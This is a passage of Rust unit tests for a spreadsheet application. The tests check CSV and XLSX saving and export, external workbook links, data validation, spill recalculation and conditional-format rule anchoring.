        s.execute("cell.set", json!({"cell": "A1", "input": "43"})).unwrap();
        s.execute("file.save", json!({})).unwrap();
        assert!(s.take_ui_requests().iter().any(|r| matches!(r, crate::UiRequest::Dialog(name, _) if name == "saveAs")));
        assert_eq!(std::fs::read(&path).unwrap(), bytes);
        assert!(s.execute("file.saveAs", json!({"path": dir.join("source.ods")})).is_err());
        assert!(s.execute("file.saveBytes", json!({"format": "ods"})).is_err());
        let output = dir.join("converted.xlsx");
        s.execute("file.saveAs", json!({"path": output})).unwrap();
        assert!(!s.doc().unwrap().is_dirty());
        assert_eq!(std::fs::read(&path).unwrap(), bytes);
        s.execute("file.open", json!({"name": "converted.xlsx", "base64": crate::io::base64_encode(&std::fs::read(output).unwrap())})).unwrap();
        assert_eq!(v(&s, "A1"), Value::Number(43.0));
    }
    std::fs::remove_dir_all(dir).unwrap();
}

/// Open a `;` CSV by path (a double-click), edit, Save: the file keeps its `;` separator.
#[test]
#[cfg(not(target_arch = "wasm32"))]
fn saving_an_opened_semicolon_csv_keeps_semicolons() {
    let nonce = unique_nonce();
    let dir = std::env::temp_dir().join(format!("gridcraft-csv-{}-{nonce}", std::process::id()));
    std::fs::create_dir(&dir).unwrap();
    let path = dir.join("cut list.csv");
    std::fs::write(&path, "1;511;184;P3_L1_led;2162PE;16;;1244121406FB\r\n1;562;510;P3_pod;2162PE;19;;124412140710\r\n").unwrap();
    let mut s = s();
    s.execute("file.open", json!({"path": path})).unwrap();
    s.execute("cell.set", json!({"cell": "B2", "input": "600"})).unwrap();
    s.execute("file.save", json!({})).unwrap();
    assert_eq!(
        std::fs::read_to_string(&path).unwrap(),
        "1;511;184;P3_L1_led;2162PE;16;;1244121406FB\r\n1;600;510;P3_pod;2162PE;19;;124412140710\r\n"
    );
    let exported = dir.join("export.csv");
    s.execute("file.exportCsv", json!({"path": exported})).unwrap();
    assert!(std::fs::read_to_string(&exported).unwrap().starts_with("1;511;184;"));
    let saved = s.execute("file.saveBytes", json!({"format": "csv"})).unwrap();
    let bytes = crate::io::base64_decode(saved["base64"].as_str().unwrap()).unwrap();
    assert!(bytes.starts_with(b"1;511;184;"));
    std::fs::remove_dir_all(dir).unwrap();
}

/// `file.exportCsv` writes displayed text by default (Excel's Save As CSV); `values: true` writes the
/// raw values for automation: full precision, ISO dates and times.
#[test]
#[cfg(not(target_arch = "wasm32"))]
fn export_csv_values_writes_raw_values_and_the_default_stays_displayed_text() {
    let mut s = s();
    for (cell, input, code) in [
        ("A1", "1234.5", "$#,##0.00"),
        ("B1", "0.123456789", "0.00"),
        ("C1", "46023", "d-mmm-yy"),
        ("D1", "46023.5", "yyyy-mm-dd hh:mm"),
        ("E1", "0.75", "h:mm"),
        ("F1", "TRUE", "General"),
        ("G1", "a,b", "General"),
        ("H1", "=1/0", "General"),
        ("I1", "1", "h:mm"),
        ("J1", "1.5", "h:mm"),
        ("K1", "46023", "yyyy-mm-dd hh:mm"),
        ("L1", "1.5", "[h]:mm"),
        ("M1", "2.5", "[>=3]yyyy-mm-dd;[<3]hh:mm"),
    ] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
        s.execute("home.numberFormat", json!({"range": cell, "code": code})).unwrap();
    }
    #[allow(clippy::disallowed_methods)] // native-only test: a unique temp dir name
    let nonce = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_nanos();
    let dir = std::env::temp_dir().join(format!("gridcraft-csv-values-{}-{nonce}", std::process::id()));
    std::fs::create_dir(&dir).unwrap();
    let displayed = dir.join("displayed.csv");
    s.execute("file.exportCsv", json!({"path": displayed})).unwrap();
    s.execute("file.exportCsv", json!({"path": dir.join("off.csv"), "values": false})).unwrap();
    let raw = dir.join("raw.csv");
    s.execute("file.exportCsv", json!({"path": raw, "values": true})).unwrap();
    let saved = s.execute("file.saveBytes", json!({"format": "csv"})).unwrap();
    let default = crate::io::base64_decode(saved["base64"].as_str().unwrap()).unwrap();
    // The default export is byte for byte what Save As CSV writes, and `values: false` is the default.
    assert_eq!(std::fs::read(&displayed).unwrap(), default);
    assert_eq!(std::fs::read(dir.join("off.csv")).unwrap(), default);
    let default = String::from_utf8(default).unwrap();
    assert!(default.starts_with("\"$1,234.50\",0.12,1-Jan-26,"), "{default}");
    assert_eq!(
        std::fs::read_to_string(&raw).unwrap(),
        "1234.5,0.123456789,2026-01-01,2026-01-01T12:00:00,18:00:00,TRUE,\"a,b\",#DIV/0!,00:00:00,12:00:00,2026-01-01T00:00:00,1.5,12:00:00\r\n"
    );
    std::fs::remove_dir_all(dir).unwrap();
}

/// A workbook whose B1 is `=[1]Sheet1!A1`, linked to `link` (an external relationship target).
fn linked_workbook(link: &str) -> Vec<u8> {
    linked_workbook_with_data(
        link,
        r#"<sheetDataSet><sheetData sheetId="0"><row r="1"><cell r="A1"><v>10</v></cell></row></sheetData></sheetDataSet>"#,
    )
}

fn linked_workbook_with_data(link: &str, data: &str) -> Vec<u8> {
    use std::io::{Cursor, Write};
    const NS_REL: &str = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";
    let types = r#"<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/><Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/><Override PartName="/xl/externalLinks/externalLink1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.externalLink+xml"/></Types>"#.to_string();
    let rels = format!(
        r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="{NS_REL}/officeDocument" Target="xl/workbook.xml"/></Relationships>"#
    );
    let book = format!(
        r#"<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="{NS_REL}"><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets><externalReferences><externalReference r:id="rId2"/></externalReferences></workbook>"#
    );
    let book_rels = format!(
        r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="{NS_REL}/worksheet" Target="worksheets/sheet1.xml"/><Relationship Id="rId2" Type="{NS_REL}/externalLink" Target="externalLinks/externalLink1.xml"/></Relationships>"#
    );
    let sheet = r#"<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="B1"><f>[1]Sheet1!A1</f><v>10</v></c></row></sheetData></worksheet>"#.to_string();
    let link_part = format!(
        r#"<externalLink xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="{NS_REL}"><externalBook r:id="rId1"><sheetNames><sheetName val="Sheet1"/></sheetNames>{data}</externalBook></externalLink>"#
    );
    let link_rels = format!(
        r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="{NS_REL}/externalLinkPath" Target="{link}" TargetMode="External"/></Relationships>"#
    );
    let mut zip = zip::ZipWriter::new(Cursor::new(Vec::new()));
    for (name, data) in [
        ("[Content_Types].xml", types),
        ("_rels/.rels", rels),
        ("xl/workbook.xml", book),
        ("xl/_rels/workbook.xml.rels", book_rels),
        ("xl/worksheets/sheet1.xml", sheet),
        ("xl/externalLinks/externalLink1.xml", link_part),
        ("xl/externalLinks/_rels/externalLink1.xml.rels", link_rels),
    ] {
        zip.start_file(name, zip::write::SimpleFileOptions::default()).unwrap();
        zip.write_all(data.as_bytes()).unwrap();
    }
    zip.finish().unwrap().into_inner()
}

#[test]
fn quoted_dde_item_with_punctuation_is_accepted_on_entry() {
    let mut s = s();
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    wb.external_books = vec![gridcraft_model::ExternalBook {
        opaque: true,
        items: vec![("'bid[slot]!ask'".into(), Value::Number(8.0)), ("bid[slot]!ask".into(), Value::Number(9.0)), ("".into(), Value::Number(7.0))],
        ..Default::default()
    }]
    .into();
    let formula = "=[1]!'''bid[slot]!ask'''";
    s.execute("cell.set", json!({"cell": "A1", "input": formula})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(8.0));
    assert_eq!(s.execute("cell.get", json!({"cell": "A1"})).unwrap()["formula"], formula);
    for (cell, input, expected) in [("A2", "=[1]!'bid[slot]!ask'", 9.0), ("A3", "=[1]!''", 7.0)] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
        assert_eq!(v(&s, cell), Value::Number(expected));
    }
    assert!(s.execute("cell.set", json!({"cell": "A1", "input": "=[2]!'''bid[slot]!ask'''"})).is_err());
}

#[test]
fn a_linked_sheet_without_sheet_data_keeps_its_formula_cache_through_reopen() {
    // Synthetic XLSX: the link lists Sheet1, but provides no sheetData for it.
    let mut s = s();
    let bytes = linked_workbook_with_data("Missing.xlsx", "");
    s.execute("file.open", json!({"name": "Linked.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    assert_eq!(v(&s, "B1"), Value::Number(10.0));
    s.execute("formulas.calculateNow", json!({})).unwrap();
    assert_eq!(v(&s, "B1"), Value::Number(10.0));
    s.execute("cell.set", json!({"cell": "A1", "input": "99"})).unwrap();
    assert_eq!(v(&s, "B1"), Value::Number(10.0));
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Empty);
    assert_eq!(v(&s, "B1"), Value::Number(10.0));
    let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    s.execute("file.open", json!({"name": "Reopened.xlsx", "base64": saved["base64"]})).unwrap();
    s.execute("formulas.calculateNow", json!({})).unwrap();
    assert_eq!(v(&s, "B1"), Value::Number(10.0));
    assert_eq!(s.execute("cell.get", json!({"cell": "B1"})).unwrap()["formula"], "=[1]Sheet1!A1");
}

/// The Excel-cached values in the public SpreadsheetBench 59932 workbooks show 0 for
/// `='[1]Stock '!B6`, a cell the failed (`refreshError`) linked sheet didn't save, while the Enron
/// workbooks converted from `.xls` show `#REF!` for such cells; nothing in the link part tells
/// them apart. The formula keeps the value Excel saved until it is entered again, and the link
/// part is saved byte for byte.
#[test]
fn an_uncached_cell_of_a_failed_linked_sheet_keeps_the_saved_formula_value() {
    use std::io::Read;
    let part = |bytes: &[u8]| {
        let mut zip = zip::ZipArchive::new(std::io::Cursor::new(bytes)).unwrap();
        let mut out = Vec::new();
        zip.by_name("xl/externalLinks/externalLink1.xml").unwrap().read_to_end(&mut out).unwrap();
        out
    };
    // Synthetic XLSX: B1 is `=[1]Sheet1!A1` saved as 10; the failed sheet saved only B2.
    let partial = r#"<sheetDataSet><sheetData sheetId="0" refreshError="1"><row r="2"><cell r="B2"><v>5</v></cell></row></sheetData></sheetDataSet>"#;
    let bytes = linked_workbook_with_data("Gone.xlsx", partial);
    let mut s = s();
    s.execute("file.open", json!({"name": "Linked.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    s.execute("formulas.calculateNow", json!({})).unwrap();
    assert_eq!(v(&s, "B1"), Value::Number(10.0));
    s.execute("cell.set", json!({"cell": "C1", "input": "=B1+[1]Sheet1!B2"})).unwrap();
    assert_eq!(v(&s, "C1"), Value::Number(15.0));
    let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    let saved = crate::io::base64_decode(saved["base64"].as_str().unwrap()).unwrap();
    assert_eq!(part(&saved), part(&bytes));
    s.execute("file.open", json!({"name": "Reopened.xlsx", "base64": crate::io::base64_encode(&saved)})).unwrap();
    s.execute("formulas.calculateNow", json!({})).unwrap();
    assert_eq!(v(&s, "B1"), Value::Number(10.0));
    assert_eq!(v(&s, "C1"), Value::Number(15.0));
    // Entered again, the formula is calculated: the uncached cell is #REF!.
    s.execute("cell.set", json!({"cell": "B1", "input": "=[1]Sheet1!A1"})).unwrap();
    assert_eq!(v(&s, "B1"), Value::Error(gridcraft_core::CellError::Ref));
    let recalculated = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    s.execute("file.open", json!({"name": "Recalculated.xlsx", "base64": recalculated["base64"]})).unwrap();
    assert_eq!(v(&s, "B1"), Value::Error(gridcraft_core::CellError::Ref));
    // A failed sheet that saved no cells is #REF! throughout, as Excel's caches show.
    let bytes = linked_workbook_with_data("Gone.xlsx", r#"<sheetDataSet><sheetData sheetId="0" refreshError="1"/></sheetDataSet>"#);
    s.execute("file.open", json!({"name": "Empty.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    s.execute("formulas.calculateNow", json!({})).unwrap();
    assert_eq!(v(&s, "B1"), Value::Error(gridcraft_core::CellError::Ref));
}

/// The target of the linked workbook in a saved file.
fn link_target(path: &std::path::Path) -> String {
    use std::io::Read;
    let mut zip = zip::ZipArchive::new(std::io::Cursor::new(std::fs::read(path).unwrap())).unwrap();
    let mut rels = String::new();
    zip.by_name("xl/externalLinks/_rels/externalLink1.xml.rels").unwrap().read_to_string(&mut rels).unwrap();
    let (_, after) = rels.split_once("Target=\"").unwrap();
    after.split_once('"').unwrap().0.to_string()
}

/// Save As into another folder keeps the link on the same file, as Excel does: the relative path
/// is rewritten from the new folder (#801).
#[test]
#[cfg(not(target_arch = "wasm32"))]
fn save_as_into_another_folder_keeps_linked_workbooks_on_the_same_file() {
    let nonce = unique_nonce();
    let a = std::env::temp_dir().join(format!("gridcraft-links-{}-{nonce}", std::process::id()));
    let b = a.join("b");
    std::fs::create_dir_all(&b).unwrap();
    let dest = a.join("Dest.xlsx");
    std::fs::write(&dest, linked_workbook("Source.xlsx")).unwrap();
    let mut s = s();
    s.execute("file.open", json!({"path": dest})).unwrap();
    s.execute("file.saveAs", json!({"path": b.join("Dest.xlsx")})).unwrap();
    assert_eq!(link_target(&b.join("Dest.xlsx")), "../Source.xlsx");
    // Saved again into the folder it was read from, the path is the one it was read with.
    s.execute("file.saveAs", json!({"path": a.join("Copy.xlsx")})).unwrap();
    assert_eq!(link_target(&a.join("Copy.xlsx")), "Source.xlsx");
    // Read from a subfolder and saved into its parent, the path goes down into the subfolder.
    let deep = b.join("Deep.xlsx");
    std::fs::write(&deep, linked_workbook("Source.xlsx")).unwrap();
    let mut s = Session::new();
    s.execute("file.open", json!({"path": deep})).unwrap();
    s.execute("file.saveAs", json!({"path": a.join("Deep.xlsx")})).unwrap();
    assert_eq!(link_target(&a.join("Deep.xlsx")), "b/Source.xlsx");
    std::fs::remove_dir_all(a).unwrap();
}

/// A typo like `report.cvs` must not quietly write an XLSX under that name and adopt it as the
/// document's file.
#[test]
#[cfg(not(target_arch = "wasm32"))]
fn saving_to_an_unknown_extension_is_refused() {
    let nonce = unique_nonce();
    let dir = std::env::temp_dir().join(format!("gridcraft-unknown-ext-{}-{nonce}", std::process::id()));
    std::fs::create_dir(&dir).unwrap();
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    for name in ["report.cvs", "report"] {
        let path = dir.join(name);
        let e = s.execute("file.save", json!({"path": path})).unwrap_err().to_string();
        assert!(e.contains(".xlsx"), "{name}: {e}");
        assert!(!path.exists(), "{name} was written");
    }
    let d = s.doc().unwrap();
    assert!(d.path.is_none());
    assert!(d.is_dirty());
    assert!(s.execute("file.saveBytes", json!({"format": "foo"})).is_err());
    s.execute("file.save", json!({"path": dir.join("report.csv")})).unwrap();
    std::fs::remove_dir_all(dir).unwrap();
}

/// Saving reports what the file was written without: two names that differ only in case can't
/// both be in an XLSX.
#[test]
#[cfg(not(target_arch = "wasm32"))]
fn save_reports_what_the_file_is_written_without() {
    let nonce = unique_nonce();
    let dir = std::env::temp_dir().join(format!("gridcraft-save-warn-{}-{nonce}", std::process::id()));
    std::fs::create_dir(&dir).unwrap();
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    let r = s.execute("file.save", json!({"path": dir.join("clean.xlsx")})).unwrap();
    assert!(r.get("warnings").is_none(), "{r}");
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    for name in ["Rate", "RATE"] {
        wb.names.push(gridcraft_model::DefinedName {
            name: name.into(),
            scope: None,
            formula: "1".into(),
            comment: String::new(),
            hidden: false,
            uid: Default::default(),
            legacy_grid: false,
        });
    }
    let r = s.execute("file.save", json!({"path": dir.join("names.xlsx")})).unwrap();
    let warnings = r["warnings"].as_array().unwrap();
    assert!(warnings.len() == 1 && warnings[0].as_str().unwrap().contains("differ only in case"), "{r}");
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn saving_bytes_reports_table_renames() -> Result<(), Box<dyn std::error::Error>> {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1:A2", "values": [["Header"], [1]]}))?;
    s.execute("insert.table", json!({"range": "A1:A2", "name": "DataRows"}))?;
    let clean = s.execute("file.saveBytes", json!({}))?;
    assert!(clean.get("warnings").is_none());
    let sheet = std::sync::Arc::make_mut(&mut s.doc_mut()?.wb).sheet_mut(0).ok_or("missing sheet")?;
    sheet.tables[0].name = "Data?Rows".into();
    let saved = s.execute("file.saveBytes", json!({}))?;
    assert_eq!(saved["warnings"], json!([r#"Table "Data?Rows" on sheet "Sheet1" was renamed to "Data_Rows"."#]));
    let bytes = saved["base64"].as_str().and_then(crate::io::base64_decode).ok_or("missing workbook bytes")?;
    assert_eq!(saved["bytes"], json!(bytes.len()));
    let (wb, warnings) = crate::io::open_bytes("Book.xlsx", &bytes)?;
    assert!(warnings.is_empty(), "{warnings:?}");
    assert_eq!(wb.table("Data_Rows"), Some((0, 0)));
    Ok(())
}

/// An XLSX opened by its content under an unknown extension (`budget.dat`) saves back to its own
/// file as XLSX; a Save As to another unknown extension is still refused.
#[test]
#[cfg(not(target_arch = "wasm32"))]
fn an_xlsx_opened_under_an_unknown_extension_saves_back_as_xlsx() {
    let nonce = unique_nonce();
    let dir = std::env::temp_dir().join(format!("gridcraft-dat-{}-{nonce}", std::process::id()));
    std::fs::create_dir(&dir).unwrap();
    let path = dir.join("budget.dat");
    let mut src = s();
    src.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    std::fs::write(&path, crate::io::save_bytes(&src.doc().unwrap().wb, "book.xlsx").unwrap()).unwrap();
    let mut s = s();
    s.execute("file.open", json!({"path": path})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "2"})).unwrap();
    s.execute("file.save", json!({})).unwrap();
    assert!(!s.doc().unwrap().is_dirty());
    let bytes = std::fs::read(&path).unwrap();
    assert_eq!(gridcraft_xlsx::sniff(&bytes), gridcraft_xlsx::Format::Xlsx);
    let (wb, _) = crate::io::open_bytes("book.xlsx", &bytes).unwrap();
    assert_eq!(wb.active().unwrap().value(CellRef::parse("A1").unwrap()), Value::Number(2.0));
    assert!(s.execute("file.saveAs", json!({"path": dir.join("copy.foo")})).is_err());
    assert!(!dir.join("copy.foo").exists());
    // A text file under an unknown extension opens as CSV: Save doesn't turn it into an XLSX.
    let notes = dir.join("notes.dat");
    std::fs::write(&notes, "a,b\r\n").unwrap();
    s.execute("file.open", json!({"path": notes})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "c"})).unwrap();
    assert!(s.execute("file.save", json!({})).is_err());
    assert_eq!(std::fs::read_to_string(&notes).unwrap(), "a,b\r\n");
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn validation_formulas_are_relative_and_see_the_new_value() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "B1", "values": [[1], [100]]})).unwrap();
    s.execute("data.validation", json!({"range": "A1:A2", "type": "custom", "formula1": "=A1>10"})).unwrap();
    s.execute("data.validation", json!({"range": "C1:C2", "type": "whole", "operator": "lessOrEqual", "formula1": "=B1"})).unwrap();
    let ok = |s: &mut Session, cell: &str, input: &str| s.execute("data.validate", json!({"cell": cell, "input": input})).unwrap()["ok"] == true;
    assert!(ok(&mut s, "A1", "20"));
    assert!(!ok(&mut s, "A2", "5"));
    assert!(ok(&mut s, "C2", "50"));
    assert!(!ok(&mut s, "C1", "50"));
}

/// Every value of the active sheet as the incremental recalculation left it must equal a full one.
fn assert_matches_full_recalc(s: &Session) {
    let wb = &s.doc().unwrap().wb;
    let mut fresh = (**wb).clone();
    gridcraft_calc::Calc::new().recalc_all(&mut fresh);
    let (a, b) = (wb.active().unwrap(), fresh.active().unwrap());
    for row in 0..30 {
        for col in 0..12 {
            let cell = CellRef { row, col };
            assert_eq!(a.value(cell), b.value(cell), "{cell} in memory vs after a full recalc");
        }
    }
}

#[test]
fn filling_a_formula_next_to_a_spill_matches_a_full_recalc() {
    // Found by the command-sequence fuzzer: C14 spills along row 14; filling `=D14:E18` over
    // E13:F13 puts two array formulas whose areas run into that spill and into each other. The
    // incremental pass left F13 as #SPILL! while a full recalc gave F13 its array and C14
    // #SPILL!. The spill that already exists keeps its cells (as in Excel), in both.
    let mut s = s();
    s.execute("range.setValues", json!({"range": "B18", "values": [[1], [2], [3], [4], [5], [6], [7]]})).unwrap();
    s.execute("cell.set", json!({"cell": "C14", "input": "=TRANSPOSE(B18:B24)"})).unwrap();
    s.execute("selection.set", json!({"range": "E13"})).unwrap();
    s.execute("range.fill", json!({"range": "E13:F13", "input": "=D14:E18"})).unwrap();
    assert_eq!(v(&s, "C14"), Value::Number(1.0));
    assert_eq!(v(&s, "I14"), Value::Number(7.0));
    assert_eq!(v(&s, "F13"), Value::Error(gridcraft_core::CellError::Spill));
    assert_matches_full_recalc(&s);
}

#[test]
fn overlapping_spills_keep_the_one_that_exists_whichever_anchor_is_first() {
    use gridcraft_core::CellError::Spill;
    // E10 spills along row 10, F8 down over F10: F8 is first in reading order, E10 may be first
    // to spill. Excel keeps whichever spilled first.
    for (first, second) in [(("E10", "=SEQUENCE(1,3)"), ("F8", "=SEQUENCE(5)")), (("F8", "=SEQUENCE(5)"), ("E10", "=SEQUENCE(1,3)"))] {
        let mut s = s();
        s.execute("cell.set", json!({"cell": first.0, "input": first.1})).unwrap();
        s.execute("cell.set", json!({"cell": second.0, "input": second.1})).unwrap();
        assert_ne!(v(&s, first.0), Value::Error(Spill), "{} keeps its cells", first.0);
        assert_eq!(v(&s, second.0), Value::Error(Spill), "{} is blocked", second.0);
        assert_matches_full_recalc(&s);
        // Clearing the winner lets the other one spill.
        s.execute("edit.clearContents", json!({"range": first.0})).unwrap();
        assert_ne!(v(&s, second.0), Value::Error(Spill), "{} spills once {} is cleared", second.0, first.0);
        assert_matches_full_recalc(&s);
    }
}

#[test]
fn a_spill_growing_into_another_and_back_matches_a_full_recalc_at_every_step() {
    use gridcraft_core::CellError::Spill;
    // Both arrays already spill; F8 (first in reading order) grows down over E10's spill, is
    // #SPILL! because E10 holds those cells (as in Excel), shrinks back and spills again, then the
    // steps are undone, redone, edited inside the contested area and cleared. Every state must
    // match a full recalc.
    let mut s = s();
    s.execute("cell.set", json!({"cell": "H1", "input": "1"})).unwrap();
    s.execute("cell.set", json!({"cell": "F8", "input": "=SEQUENCE(H1)"})).unwrap();
    s.execute("cell.set", json!({"cell": "E10", "input": "=SEQUENCE(1,3)*10"})).unwrap();
    assert_eq!(v(&s, "G10"), Value::Number(30.0));
    assert_matches_full_recalc(&s);
    let steps: [(&str, serde_json::Value); 9] = [
        ("cell.set", json!({"cell": "H1", "input": "5"})),
        ("cell.set", json!({"cell": "E10", "input": "=SEQUENCE(1,2)*10"})),
        ("cell.set", json!({"cell": "H1", "input": "1"})),
        ("edit.undo", json!({})),
        ("edit.undo", json!({})),
        ("edit.redo", json!({})),
        ("cell.set", json!({"cell": "F11", "input": "x"})),
        ("cell.set", json!({"cell": "H1", "input": "2"})),
        ("edit.clearContents", json!({"range": "E8:F10"})),
    ];
    for (i, (id, params)) in steps.iter().enumerate() {
        s.execute(id, params.clone()).unwrap();
        assert_matches_full_recalc(&s);
        if i == 0 {
            // Both held a spill: E10 holds F10, so it keeps it and F8 is blocked.
            assert_eq!(v(&s, "F8"), Value::Error(Spill));
            assert_eq!(v(&s, "F10"), Value::Number(20.0));
        }
        if i == 2 {
            assert_eq!(v(&s, "E10"), Value::Number(10.0));
            assert_eq!(v(&s, "F10"), Value::Number(20.0));
        }
        if i == 3 {
            // Undone back to the grown F8, blocked again.
            assert_eq!(v(&s, "F8"), Value::Error(Spill));
            assert_eq!(v(&s, "F10"), Value::Number(20.0));
        }
        if i == 8 {
            assert_eq!((v(&s, "F8"), v(&s, "E10"), v(&s, "F9")), (Value::Empty, Value::Empty, Value::Empty));
        }
    }
}

#[test]
fn overlapping_spills_with_no_history_go_to_the_earlier_anchor() {
    use gridcraft_core::CellError::Spill;
    // A workbook calculated for the first time (a file that carries no layout) has no entry
    // order: the anchor first in reading order wins, whatever order the formulas were set in.
    for order in [["E10", "F8"], ["F8", "E10"]] {
        let mut s = s();
        for a in order {
            let input = if a == "E10" { "=SEQUENCE(1,3)" } else { "=SEQUENCE(5)" };
            s.execute("cell.set", json!({"cell": a, "input": input})).unwrap();
        }
        let mut fresh = (*s.doc().unwrap().wb).clone();
        for i in 0..fresh.sheets.len() {
            let sh = fresh.sheet_mut(i).unwrap();
            sh.spill.clear();
            sh.spill_ranges.clear();
        }
        gridcraft_calc::Calc::new().recalc_all(&mut fresh);
        let a = fresh.active().unwrap();
        let cell = |r: &str| a.value(CellRef::parse(r).unwrap());
        assert_ne!(cell("F8"), Value::Error(Spill), "order {order:?}");
        assert_eq!(cell("E10"), Value::Error(Spill), "order {order:?}");
    }
}

#[test]
fn multi_area_rule_formulas_are_relative_to_the_top_left_cell_of_all_areas() {
    // Issue #3152: Excel writes the formula for the top-left cell of all the areas (H26), whatever
    // order they are listed in, not for the first area listed (H62).
    let mut s = s();
    s.execute("range.setValues", json!({"range": "F26:F27", "values": [[4], [5]]})).unwrap();
    s.execute("data.validation", json!({"range": "H62:H68,H26:H27,H93:H95", "type": "custom", "formula1": "=MOD($H26,$F26)=0"})).unwrap();
    let ok = |s: &mut Session, cell: &str, input: &str| s.execute("data.validate", json!({"cell": cell, "input": input})).unwrap()["ok"] == true;
    assert!(ok(&mut s, "H26", "4"));
    assert!(ok(&mut s, "H26", "8"));
    assert!(!ok(&mut s, "H26", "3"));
    assert!(ok(&mut s, "H27", "10"));
    assert!(!ok(&mut s, "H27", "4"));

    // Conditional formats anchor on the same cell: `=D2>0` on D5:D6,D2:D3 checks D2 at D2.
    s.execute("range.setValues", json!({"range": "D2:D6", "values": [[1], [0], [0], [1], [0]]})).unwrap();
    s.execute("home.conditionalFormat", json!({"range": "D5:D6,D2:D3", "rule": {"type": "expression", "formula": "=D2>0", "preset": "greenFill"}}))
        .unwrap();
    let wb = s.doc().unwrap().wb.clone();
    let mut cache = crate::cf::CfCache::new();
    let mut styled = |c: &str| cache.look(&wb, 0, CellRef::parse(c).unwrap()).and_then(|l| l.style).is_some();
    assert_eq!([styled("D2"), styled("D3"), styled("D5"), styled("D6")], [true, false, true, false]);
}

#[test]
fn removing_a_rules_top_left_cell_rewrites_its_formulas_for_the_new_one() {
    let mut s = s();
    let ok = |s: &mut Session, cell: &str, input: &str| s.execute("data.validate", json!({"cell": cell, "input": input})).unwrap()["ok"] == true;
    let f1 = |s: &Session| s.doc().unwrap().wb.active().unwrap().validations[0].f1.clone();

    // One area: clearing A1 off A1:A9 leaves A2:A9, whose cells still check themselves.
    s.execute("data.validation", json!({"range": "A1:A9", "type": "custom", "formula1": "=A1>10"})).unwrap();
    s.execute("data.validation", json!({"range": "A1", "clear": true})).unwrap();
    assert_eq!(f1(&s), "A2>10");
    assert!(ok(&mut s, "A2", "20"));
    assert!(!ok(&mut s, "A2", "5"));
    s.execute("data.validation", json!({"range": "A1:A9", "clear": true})).unwrap();

    // Several areas: clearing H26 moves the top-left cell to H27, where `$H27,$F27` is checked.
    s.execute("range.setValues", json!({"range": "F26:F27", "values": [[4], [5]]})).unwrap();
    s.execute("data.validation", json!({"range": "H62:H68,H26:H27", "type": "custom", "formula1": "=MOD($H26,$F26)=0"})).unwrap();
    s.execute("data.validation", json!({"range": "H26", "clear": true})).unwrap();
    assert_eq!(f1(&s), "MOD($H27,$F27)=0");
    assert!(ok(&mut s, "H27", "10"));
    assert!(!ok(&mut s, "H27", "4"));
    // Absolute and literal formulas don't move.
    s.execute("data.validation", json!({"range": "J1:J3", "type": "list", "formula1": "=$B$1:$B$2"})).unwrap();
    s.execute("data.validation", json!({"range": "J1", "clear": true})).unwrap();
    let dv = s.doc().unwrap().wb.active().unwrap().validations.iter().find(|d| d.ranges[0].a1() == "J2:J3").unwrap().f1.clone();
    assert_eq!(dv, "$B$1:$B$2");

    // Conditional formats: Clear Rules on D2 drops the D2:D3 area, and D5:D6 keeps reading itself.
    s.execute("range.setValues", json!({"range": "D2:D6", "values": [[1], [0], [0], [0], [1]]})).unwrap();
    s.execute("home.conditionalFormat", json!({"range": "D5:D6,D2:D3", "rule": {"type": "expression", "formula": "=D2>0", "preset": "greenFill"}}))
        .unwrap();
    s.execute("range.setValues", json!({"range": "E2:E6", "values": [[1], [0], [0], [0], [1]]})).unwrap();
    s.execute("range.setValues", json!({"range": "G2:G6", "values": [[0], [9], [9], [9], [0]]})).unwrap();
    s.execute(
        "home.conditionalFormat",
        json!({"range": "E5:E6,E2:E3", "rule": {"type": "cellIs", "operator": "greater", "value": "=G2", "preset": "lightRedFill"}}),
    )
    .unwrap();
    s.execute("home.clearRules", json!({"range": "D2,E2"})).unwrap();
    let rules: Vec<gridcraft_model::CfRule> = s.doc().unwrap().wb.active().unwrap().cond_formats.iter().map(|c| c.rule.clone()).collect();
    assert!(rules.iter().any(|r| matches!(r, gridcraft_model::CfRule::Expression { formula, .. } if formula == "D5>0")), "{rules:?}");
    assert!(rules.iter().any(|r| matches!(r, gridcraft_model::CfRule::CellIs { a, .. } if a == "G5")), "{rules:?}");
